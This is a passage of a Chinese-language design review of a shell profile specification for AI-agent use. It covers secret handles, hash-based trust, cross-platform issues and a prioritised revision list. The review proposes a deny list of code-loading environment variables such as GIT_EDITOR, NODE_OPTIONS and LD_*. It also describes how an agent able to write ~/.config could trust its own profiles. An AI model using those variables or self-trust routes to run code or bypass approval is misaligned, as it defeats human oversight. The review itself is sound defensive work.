- **建议修订**：二选一：(a) 从 v2 删除该项；(b) 定义「REPL 默认 profile」= REPL 启动时读一个**普通的用户目录 profile**（名如 `repl`），且**该 profile 与 agent 路径用同一套信任/校验规则**，提示符前缀 `[repl]` 必须显示（§11.3 已有），并写入 §13.3 不做清单「按调用类型决定加载哪些文件」。

#### m7 · `--compat` 兼容层下 profile 的适用范围未说明

- **定位**：§4.4 `[defaults.<cmd>]`；§6 作用域表；v3 §5.1-25。
- **原文引用**：「`defaults.<cmd>` 不是内置命令 ⇒ `E_PROFILE_UNKNOWN_CMD`」
- **问题**：MVP 含 `--compat` 最小兼容层（v3 §5.1-25）。`--compat` 模式下 `[env]`/`cwd` 显然适用，但 `[defaults.<cmd>]` 只能引用主语言命令签名（`describe`），兼容层里的 `ls`/`grep` 是外部程序还是严格化内置？未说明；`--compat` 模式下 `check <script> --profile X` 的 `W_CD_UNDER_PROFILE` 是否仍适用（Bash 顶层 `cd` 语义不同）也未说明。
- **建议修订**：§6 加一行：「profile 在主语言与 `--compat` 两种入口下规则相同；`[defaults]` 只引用主语言命令签名，`--compat` 脚本中 `[defaults]` 不生效（fix：显式写参数）」。

#### m8 · 五种可见性界面重叠，缺少「哪个是真相」的裁决

- **定位**：§7.4 `profile list/show`；§10.1 `profile_applied.defaults`；§11.1 `--explain`；§11.3 envelope `profile` 字段；§11.4 审计。
- **原文引用**：§11.3「非 TTY 机器输出的 envelope 默认带 `"profile": "web-tests@9f3a"`（≈ 6 tok）」
- **问题**：envelope 的 `name@hash8`、`--explain.profile.hash`、`profile list[].hash`、审计 `profile.sha256`、`profile_applied.defaults` 五处都报 profile 信息，但 hash 截断长度（8 vs 全长）、来源字段（`source: "file:…"` vs `"session:build1"` vs `trust: "user"`）各不相同；C-A4 要求 plan/apply 一致，而 envelope（apply 时）与 `--explain`（plan 时）的一致性没有验收项（t2 自己提议的验收 9b「envelope 值与 `--explain.profile.hash` 一致」未被 §16 采纳）。
- **建议修订**：统一 hash8 为 envelope 与 `profile list` 的展示形式、全长为 `--explain`/审计的记录形式，并在 §16 增补 t2 的 9b。

#### m9 · 验收 25「逐字节相同」未排除 envelope 元数据

- **定位**：§16 验收 25；§11.3。
- **原文引用**：「`--explain` 的 `cwd / env_diff.set / defaults` 作为显式 flag 重传，同一脚本三端输出逐字节相同」
- **问题**：带 `--profile` 的调用 envelope 有 `"profile": "web-tests@9f3a"`，重放（不带 profile）没有；`[cwd: resolvedFrom=…]` 类 harness 回显也可能不同。按字面「输出逐字节相同」必然失败。
- **建议修订**：「脚本写向 stdout/stderr 的数据负载逐字节相同；envelope 元数据（`profile` 字段）除外，其一致性由验收 9b 单独覆盖」。

#### m10 · `--profile` 与 `session` 的 `defaults` 漂移范围未定义

- **定位**：§2.1 概念表「session（v3 §5.1-24）… cwd/env 持久」；§2.3 规则 2。
- **原文引用**：规则 2「会话内 agent 显式 `cd /x` 后，以 `cwd = /y` 的 profile 调用，实际 cwd = `/x`」
- **问题**：v3 §5.1-24 的 session 持久化「cwd/env」，不含 defaults。因此 `[defaults]` 不可能漂移，但 §2.3 的「三层可解释」只讲了 cwd；session 内 `with-env`/`export` 对 env 的漂移与 profile `[env]` 的交互（哪些 key 算 drift、drift 的 `unset` 如何表示）没有形式化定义，验收 30 也只测 cwd。
- **建议修订**：§2.3 增加一张 env 三层表：profile `[env]` 为底座、session 内显式 `with-env`/`export` 覆盖为 drift、本次 cli `--env` 最高；`--explain.overrides[]` 对 env 同时列 `winner: "session"` 与 `winner: "cli"`。

### 1.4 Nit

- **n1** · §14「本文约 400 行」——实际 650 行。
- **n2** · 结论 10 说「§5.3 新增 9 条不做」、结论表第 10 行说 11 条，§13.3 实为 10 行。统一计数。
- **n3** · D7「远程 include **永不做**（v2 若开放须 `<url>#<integrity-hash>`）」——「永不做」与「v2 若开放」自相矛盾；改为「MVP 不做；v2 若开放须 …」。
- **n4** · §4.2 不合法示例的注释「`PATH = "/c/tools/bin:$PATH"` # ✗ E_PROFILE_UNKNOWN_KEY? 不——…」——在示例注释里自问自答；应直接写「⇒ `E_PROFILE_INTERPOLATION`（值含 `$PATH`）；即使写纯字面串也 ⇒ `E_PROFILE_ENV_RESERVED`（§12）」。
- **n5** · §11.2 fix 三选一「按原 hash 继续（需原文件）」——原文件已不存在时此项不可选，应改为条件渲染（C-A1 `fix[]` 只列可执行项）。
- **n6** · §11.1 `legacy_rc_pointers` 只列 `BASH_ENV`/`ENV`；`ZDOTDIR`、`PROMPT_COMMAND`、`INPUTRC` 对 `bash`/`zsh` 互操作（v3 §3.1 降级路线把 `bash -c` 列为一等外部命令）同样是指针，建议同列。

---

## 2. 设计点裁决表（维持 / 修改 / 推翻）

| # | 设计点 | 草案裁决 | 评审结论 | 级别 | 理由 |
|---|---|---|---|---|---|
| I1 | 数据非代码、只显式引用 | 不变量 | **维持**（表述加厚） | — | 原则正确；B2 是 `[env]` 的实现漏洞而非原则错误，修订后 I1 更强 |
| I2 | cwd/env/defaults flag 等价逐字节可重放 | 不变量 | **修改** | Blocker B1 / Major M6 / Minor m9 | 句柄注入方式使其不成立；带 session 时不可测；「逐字节」须排除 envelope |
| I3 | 每值可溯源、无关闭开关 | 不变量 | **维持** | — | 与 v3 删除 `check --no-check` 的处置同构，无异议 |
| §2.2 | 采纳方案 B + 吸收 C 的透明性 | 裁决 | **维持** | — | 三方案比较诚实；代价（每调用读文件）已计入 C-P7 |
| §2.4 | profile 不是状态；REPL 与 `-c` 同一套规则 | 裁决 | **维持** | Minor m6 | 原则正确；v2「REPL 默认 profile」项会从侧面破坏它，须改写 |
| D1 | PATH 修改永不做 | 裁决 | **维持** | — | 三条理由任一足够；比 t1/t2 更严格且正确 |
| D2/D3 | 无隐式层；用户/项目目录只是查找位置 | 裁决 | **维持** | — | 与 t3 实测、I1 一致；「同名 ⇒ 错」优于遮蔽 |
| D4 | MVP 无能力字段；P-1 为 v2 前置 | 裁决 | **维持** | — | 环境与策略分离的理由成立；与 SEC-08 一致 |
| D5 | 绑定到 session 创建；冲突报错 | 裁决 | **维持** | Minor m10 | 正确；env 漂移的三层形式化需补 |
| D6 | 用户目录位置信任、项目目录哈希信任 | 裁决 | **修改** | Blocker B2 / Major M5 | 位置信任 + 无摘要 + agent 可写 `~/.config` = 零门控；应统一哈希锚定、只差确认方式 |
| D7 | 只 extends 单亲链 | 裁决 | **维持**（MVP 范围见 m5） | Minor m5 | 机制正确；是否进 MVP 是范围问题非设计问题 |
| D8 | env 覆盖 + 强制可见 + 凭证名黑名单 | 裁决 | **修改** | Blocker B2 | 「覆盖 + 可见」优于 t3 的 setdefault（与 I2 的 `--env` 语义一致），但黑名单类别选错：该拒的是代码加载类而非只拒凭证类 |
| D9 | 哈希 = 规范化 IR sha256（覆盖闭包） | 裁决 | **维持**（规范化细则修改） | Major M1 | 否决 t2「脱敏形式」正确；规范化不得依赖文件系统 |
| D10 | 语言变量初值不做 | 裁决 | **维持** | — | C-S7 直接推论 |
| D11 | tools = 版本断言（MVP）+ path（v2） | 裁决 | **修改** | Major M3 | 语义正确；run 时探测撞 C-P7 |
| D12 | 统一 E_PROFILE_UNKNOWN_KEY + fix | 裁决 | **维持** | Minor m1 | 正确；同一原则应回灌到 UNTRUSTED/STALE |
| §7.3 | 哈希规范化细则 | 契约 | **修改** | Major M1 | 解 symlink / 平台大小写归一破坏确定性 |
| §7.1 | symlink 判定 | 规则 | **修改** | Major M2 | 漏 reparse point / hard link |
| §9.4 | 句柄不进 `$env` 命名空间 | 裁决 | **推翻** | Blocker B1 | 改为进命名空间 + taint 标记 + 出口脱敏 |
| §9.3 | 凭证名黑名单（仅项目目录） | 规则 | **修改** | Blocker B2 | 扩到用户目录；并增代码加载类拒绝清单 |
| §10.2 | 激活时版本探测 | 规则 | **修改** | Major M3 | 只在 check/explain/trust 探测或缓存 |
| §13.1 | MVP 12 项 | 范围 | **修改** | Major M4 / Minor m5 | `secret://` 存储依赖未定义；`extends` 可推 v2 |
| §14 | v4 整合与「依赖均已在 MVP」 | 裁决 | **修改** | Major M4 / M8 | C-X5 存储与 workspace 根两项依赖 v3 未承诺 |
| §8 | C-X1 零交互；secret 解析是能力使用 | 裁决 | **修改** | Major M5 | 需新增 `cap profile.trust`（信任存储写入） |

---

## 3. 被忽略的替代方案与跨平台冲突汇总

### 3.1 被忽略的替代方案

| 替代方案 | 为什么值得考虑 | 草案处置 | 评审意见 |
|---|---|---|---|
| **harness 侧预设**（工具调用默认值 / agent 预设）而非 shell 侧 profile | t2 §5.3 自己承认 `workdir` 是 harness 参数；本 harness 已有「agent 预设」概念，可在 harness 层注入 `workdir`/`--cwd`，不增加 shell 语法面 | 未讨论 | 不是替代而是分工：§14 应写明「harness 有预设能力时优先用预设注入 `--cwd`，profile 承载 harness 不可见的 env/defaults」，避免两层重复声明同一 cwd 产生第三处覆盖 |
| **句柄用类型化表而非 URI 字符串**：`[env] GH_TOKEN = { secret = "ci/gh-token" }` | TOML 原生结构，无需在字符串上定义 URI 语法与「整值/嵌入」规则（§9.1 的 `E_PROFILE_SECRET_HANDLE_EMBEDDED` 整条规则消失） | 未讨论 | Nit 级替代，但可删一条错误码与一条规则，建议 v2 前评估 |
| **profile 编译为 flag 重写（方案 C 作为实现而非仅不变量）** | I2 若在**构造上**成立，就不需要单独证明；`tools` 是唯一破坏「具名 flag 集」的字段 | §2.2 已比较并否决（为 extends/tools） | 维持否决，但记录：若 m5 采纳（extends 推 v2）、M3 采纳（tools 推 v2），方案 C 就重新成为可行实现，MVP 可缩为「具名 flag 集 + 哈希信任」 |

### 3.2 跨平台冲突

| 冲突点 | 位置 | 问题 | 对应意见 |
|---|---|---|---|
| 哈希中的 symlink 解析 | §7.3、§15 | symlink 需 FS 访问；Windows symlink 需特权而 junction 不需要 | M1、M2 |
| 大小写归一按「平台规则」 | §7.3、§15 | 实际按卷而非平台；同一文件不同机器哈希不同 | M1 |
| reparse point / hard link | §7.1 | 规则只覆盖 POSIX symlink | M2 |
| 退出码 | §15 | C-P8 未定义策略拒绝 | m3 |
| 秘密存储 | §8、§13.1-8 | 三端后备存储未定义（keychain / Credential Manager / Secret Service） | M4 |
| `git`/`node` 等工具的 `--version` 子进程 | §10.2 | Windows 冷启动远高于 POSIX | M3 |

---

## 4. 修订清单（按优先级）

### 进入 v2 草案前必须完成（Blocker / Major）

| # | 修订项 | 对应 | 改动位置 |
|---|---|---|---|
| R1 | 句柄进 `$env` 命名空间 + 运行时 taint 标记 + 出口脱敏；`--env` 接受 `secret://` 并同样解析；`check` 对读句柄变量给 `W_SECRET_READ` | B1 | §0.3 I2、§5.3、§9.4、§11.2、§16-25/29 |
| R2 | `[env]` 键名增「代码加载/解释器控制类」拒绝清单（`GIT_EDITOR`/`NODE_OPTIONS`/`PYTHONPATH`/`LD_*`/`SSH_ASKPASS*`/`GIT_CONFIG_*`/`HOME`/`TMPDIR`/…）；凭证名黑名单扩到用户目录 | B2 | §9.3、§12、§16-28 |
| R3 | 信任摘要显示非秘密值（句柄显示句柄） | B2 | §7.2、§7.4 |
| R4 | 用户目录与项目目录统一哈希锚定；用户目录允许非交互 `profile trust`，项目目录要求 TTY 人类确认或显式 `--i-have-reviewed` + 审计 approver | B2、M5 | §7.1、§7.2 |
| R5 | 新增具名能力 `cap profile.trust`（默认 ask、永不可从 profile/会话获得、管理 deny 优先） | M5 | §8、§13.1 |
| R6 | 哈希规范化只做纯文本变换：分隔符/`..`/盘符写法归一、去注释、key 排序；不折大小写、不解 symlink、不访问 FS | M1 | §7.3、§15、§16-30 |
| R7 | 链接判定改为「路径每个组件解析后仍在 workspace 根下且无任何链接（symlink / reparse point / hard link）」 | M2 | §7.1 |
| R8 | 工具版本探测只在 check/explain/trust 执行并缓存；`run` 只做 `command.exists()`（或 `[tools]` 推 v2） | M3 | §10.2、§12、§13.1 |
| R9 | 补「`secret://` 解析器契约」与 MVP 后备存储（三端 OS keychain），或 MVP 拒绝 `secret://` 推 v2 | M4 | §8、§13.1、§14 |
| R10 | I2 明确可测范围 = 无 session；带 session 的重放报 `E_REPLAY_SESSION_UNSUPPORTED` 直到 v2 快照 | M6 | §0.3、§5.3、§11.2、§16 |
| R11 | 修正示例：项目 profile 去 `GH_TOKEN`；验收 29 改为 `secret://` 写法 | M7 | §4.2、§11.1、§16-29 |
| R12 | 定义 workspace 根（显式锚点 = cwd 或 `--workspace`，不向上查找），作为 v4 对验收 5b 的补充 | M8 | §4.3、§14 |

### 随 v2 草案一并处理（Minor / Nit）

| # | 修订项 | 对应 |
|---|---|---|
| R13 | 合并 `E_PROFILE_UNTRUSTED`/`E_PROFILE_STALE_ALLOW`，`data.trusted_hash` 区分 | m1 |
| R14 | 删除 `env_diff.unset`（或补 schema） | m2 |
| R15 | 退出码分类：2 = 校验/用法；策略拒绝提议 3 并提请 v4 增补 C-P8；工具不满足 127/1 | m3 |
| R16 | W 规则计数、不做清单计数、篇幅 | m4、n1、n2 |
| R17 | `extends` 推 v2（或上限 3 层升为裁决） | m5 |
| R18 | 删除或改写 v2「REPL 默认 profile」；§13.3 增「不按调用类型决定加载」 | m6 |
| R19 | `--compat` 下 profile 适用范围 | m7 |
| R20 | 可见性界面统一 hash8/全长与来源字段；验收增 9b | m8 |
| R21 | 验收 25「数据负载逐字节相同，envelope 除外」 | m9 |
| R22 | env 三层（profile / session drift / cli）形式化 + 验收 30 增 env 漂移用例 | m10 |
| R23 | D7 措辞、§4.2 示例注释、§11.2 fix 条件渲染、`legacy_rc_pointers` 扩 `ZDOTDIR`/`PROMPT_COMMAND`/`INPUTRC` | n3–n6 |

---

## 5. 一页总结

PROFILE-SPEC v1 的**方向全部正确**：纯数据、显式引用、无隐式层、无 PATH、无能力字段、按规范化 IR 哈希信任、三阶段分离、每值可溯源——这八条比三份研究报告的任何一份都更严格，且每条都能追溯到 v3 裁决。它在**实现细节**上有两处被自己的不变量反噬：秘密句柄「不进 `$env`」让 I2 不成立并制造 L2 静默错误（B1）；`[env]` 的黑名单类别选错（拒凭证而非拒代码加载）加上「信任摘要只列键名」让 I1「数据非代码」在 `GIT_EDITOR`/`NODE_OPTIONS` 面前失守（B2）。两处修订都不需要推翻任何裁决：B1 改为「进命名空间 + taint 标记 + 出口脱敏」，B2 改为「代码加载类拒绝清单 + 摘要显示值 + 两根统一哈希锚定」。八个 Major 中四个是跨平台确定性问题（哈希不得依赖文件系统、reparse point、退出码、秘密存储），三个是依赖断言与范围问题（C-X5 存储、workspace 根、MVP 范围），一个是安全模型漏洞（自信任升级）。**结论：有条件接受，R1–R12 完成后可进入 PROFILE-SPEC v2。**
